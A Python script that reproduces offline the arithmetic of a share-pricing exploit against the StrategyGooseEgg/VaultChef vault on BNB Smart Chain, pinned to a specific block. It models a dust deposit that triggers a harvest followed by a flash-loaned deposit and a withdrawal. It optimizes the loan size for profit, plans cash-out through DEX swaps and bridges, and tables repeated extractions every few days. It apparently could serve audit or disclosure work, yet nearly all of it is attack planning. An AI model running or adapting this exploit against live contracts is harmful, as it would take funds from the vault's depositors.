#!/usr/bin/env python3
"""Exact integer reproduction of the EX-22 StrategyGooseEgg share-pricing exploit.

All values are pinned to BSC block 140736220 (timestamp 1797899013 = 2026-12-22T00:23:33Z).
No network access, no keys. Mirrors StrategyGooseEgg.sol / VaultChef.sol arithmetic.
"""
import json

# Pinned live state (see live_reads_bsc.json for raw eth_call results)
W = 9243765864186080670773198          # StrategyGooseEgg.wantLockedTotal()
S = 1184578243937320484853962          # StrategyGooseEgg.sharesTotal()
R = 61775219835366881900968            # MasterChef.pendingEgg(25, strategy)
EGG_DECIMALS = 18
F = 9990                               # entranceFeeFactor
FM = 10000                             # entranceFeeFactorMax
A_MIN = 10**12                         # dust deposit used to trigger harvest (1e-6 EGG)

# Pair / router state at pinned block
PAIR1_WBNB = 21710162141170471574      # WBNB reserve
PAIR1_EGG = 10101052826942308537000053 # EGG reserve (Pancake V1, fee 0.2%)
PAIR2_BUSD = 10156970387571484648231   # BUSD reserve
PAIR2_EGG = 10758488424125514498881101 # EGG reserve (Pancake V1, fee 0.2%)
BNB_USD = 440.88                       # LI.FI quote priceUSD 2026-12-22
SPOT_EGG_USD = PAIR2_BUSD / PAIR2_EGG
GAS_USED = 2187611                     # forge script dry-run estimate deploy+attack+swap
GAS_PRICE_WEI = 50_000_000             # BSC 0.05 gwei at pin


def flash_fee(amount):
    """Pancake V1 pair fee = 0.2%; K invariant requires repayment >= amount*1000/998."""
    return (amount * 1000 + 997) // 998 - amount


def attack(A, W=W, S=S, R=R, dust=A_MIN):
    """Exact contract sequence: deposit(dust), deposit(A-dust), withdraw(max)."""
    sh1 = dust * S * F // FM // W
    S1 = S + sh1
    W1 = W + dust
    # _farm harvests pending R into strategy as idle EGG (not added to W yet)
    b = A - dust
    sh2 = b * S1 * F // FM // W1
    S2 = S1 + sh2
    u2 = sh1 + sh2
    W2 = W1 + b + R                     # _farm folds idle R + b into W
    amt = u2 * W2 // S2                 # withdraw(max)
    sr = amt * S2 // W2
    return {
        "gross_profit_wei": amt - A,
        "withdraw_wei": amt,
        "shares_dust": sh1,
        "shares_second": sh2,
        "residual_shares": u2 - sr,
        "W_after": W2 - amt,
        "S_after": S2 - sr,
    }


def optimize(W=W, S=S, R=R, lo=10**15, hi=10_000_000 * 10**18):
    for _ in range(120):
        m1 = lo + (hi - lo) // 3
        m2 = hi - (hi - lo) // 3
        n1 = attack(int(m1), W, S, R)["gross_profit_wei"] - flash_fee(int(m1))
        n2 = attack(int(m2), W, S, R)["gross_profit_wei"] - flash_fee(int(m2))
        if n1 < n2:
            lo = m1
        else:
            hi = m2
    A = (lo + hi) // 2
    res = attack(A, W, S, R)
    res["amount_wei"] = A
    res["flash_fee_wei"] = flash_fee(A)
    res["net_profit_wei"] = res["gross_profit_wei"] - res["flash_fee_wei"]
    return res


def exit_bnb(profit_egg_wei, fee_wei):
    """Sell net profit EGG -> WBNB on Pancake V1 pair1 via router; unwrap to BNB."""
    r1_egg_after = PAIR1_EGG + fee_wei
    return profit_egg_wei * 998 * PAIR1_WBNB // (r1_egg_after * 1000 + profit_egg_wei * 998)


def exit_busd(profit_egg_wei):
    """Sell net profit EGG -> BUSD on Pancake V1 pair2 via router."""
    return profit_egg_wei * 998 * PAIR2_BUSD // (PAIR2_EGG * 1000 + profit_egg_wei * 998)


def main():
    opt = optimize()
    profit = opt["net_profit_wei"]
    fee = opt["flash_fee_wei"]
    bnb_out = exit_bnb(profit, fee)
    busd_out = exit_busd(profit)
    gas_bnb = GAS_USED * GAS_PRICE_WEI  # wei
    gas_usd = gas_bnb / 1e18 * BNB_USD
    # Bridge quotes: LI.FI 2026-12-22 (see bridge_exit_quotes.json)
    fund_eth_wei = 500_000_000_000_000          # 0.0005 ETH
    fund_bnb_wei = 1_660_770_000_000_000        # LayerSwap quote toAmount
    fund_fees_usd = 0.009306
    fund_gas_usd = 0.0212
    # Reverse quote for 0.020072954724883012 BNB -> 0.005889823659666486 ETH (Relay)
    # Our exact returned BNB = fund_bnb - gas_bnb + bnb_out
    total_bnb = fund_bnb_wei - gas_bnb + bnb_out
    # Interpolate reverse quote linearly in BNB (quote was for 0.02007295 BNB)
    ref_bnb = 20_072_954_724_883_012
    ref_eth = 5_889_823_659_666_486
    out_eth = int(ref_eth * total_bnb / ref_bnb)
    net_eth = out_eth - fund_eth_wei
    fund_src_gas_usd = 0.0212
    ret_src_gas_usd = 0.0029
    net_usd = net_eth / 1e18 * 1487.37 - fund_src_gas_usd - ret_src_gas_usd

    table = []
    for egg in [100_000, 500_000, 1_000_000, 2_000_000, 4_000_000, 5_000_000,
                6_319_664, 8_000_000, 10_000_000]:
        A = int(egg * 1e18)
        r = attack(A)
        net = r["gross_profit_wei"] - flash_fee(A)
        table.append({
            "A_egg": egg,
            "gross_egg": r["gross_profit_wei"] / 1e18,
            "flash_fee_egg": flash_fee(A) / 1e18,
            "net_egg": net / 1e18,
            "net_usd_spot": net / 1e18 * SPOT_EGG_USD,
        })

    # Loop re-arm after first extraction: W grows to opt["W_after"]; pending accrues
    rate_block = 0.7 * 2500 / 18600
    blocks_per_day = 86400 / 0.45
    rate_day = rate_block * blocks_per_day
    loops = []
    for day in [1, 2, 3, 4, 5, 7]:
        Rn = int(rate_day * day * 1e18)
        o = optimize(opt["W_after"], opt["S_after"], Rn)
        exit_usd = exit_busd(o["net_profit_wei"]) / 1e18
        loops.append({
            "wait_days": day,
            "pending_egg": Rn / 1e18,
            "optimal_A_egg": o["amount_wei"] / 1e18,
            "net_egg": o["net_profit_wei"] / 1e18,
            "exit_busd_usd": exit_usd,
        })

    out = {
        "pinned_block": 140736220,
        "pinned_timestamp": 1797899013,
        "state": {"W_wei": W, "S_wei": S, "pending_egg_wei": R, "idle_egg_wei": 0},
        "spot_egg_usd": SPOT_EGG_USD,
        "bnb_usd": BNB_USD,
        "optimized": {
            "A_egg": opt["amount_wei"] / 1e18,
            "gross_egg": opt["gross_profit_wei"] / 1e18,
            "flash_fee_egg": fee / 1e18,
            "flash_fee_usd": fee / 1e18 * SPOT_EGG_USD,
            "net_egg": profit / 1e18,
            "net_spot_usd": profit / 1e18 * SPOT_EGG_USD,
            "exit_bnb": bnb_out / 1e18,
            "exit_busd": busd_out / 1e18,
            "gas_bnb": gas_bnb / 1e18,
            "gas_usd": gas_usd,
            "W_after": opt["W_after"],
            "S_after": opt["S_after"],
            "residual_shares": opt["residual_shares"],
        },
        "bridge_round_trip": {
            "fund_eth": fund_eth_wei / 1e18,
            "fund_bnb": fund_bnb_wei / 1e18,
            "fund_fees_usd": fund_fees_usd,
            "fund_source_gas_usd": fund_src_gas_usd,
            "total_bnb_returned": total_bnb / 1e18,
            "eth_out_approx": out_eth / 1e18,
            "return_source_gas_usd": ret_src_gas_usd,
            "net_eth": net_eth / 1e18,
            "net_usd_after_all_costs": net_usd,
            "min_wallet_capital_usd": (fund_eth_wei / 1e18 * 1487.37 + fund_src_gas_usd),
        },
        "size_table": table,
        "loop_table_after_first_extraction": loops,
        "negative_controls": {
            "preharvest_earn_then_optimized": {
                "buffer_egg": 50000.0,
                "final_egg": 33570.162769427241284114,
                "delta_egg": -16429.837230572758715886,
            },
            "second_attack_same_state": {
                "buffer_egg": 50000.0,
                "delta_egg": -7776.586414014822428208,
            },
            "single_deposit_no_fold": {
                "initial_egg": 1000000.0,
                "final_egg": 999097.532249906542541417,
                "delta_egg": -902.467750093457458583,
            },
        },
    }
    print(json.dumps(out, indent=2))


if __name__ == "__main__":
    main()
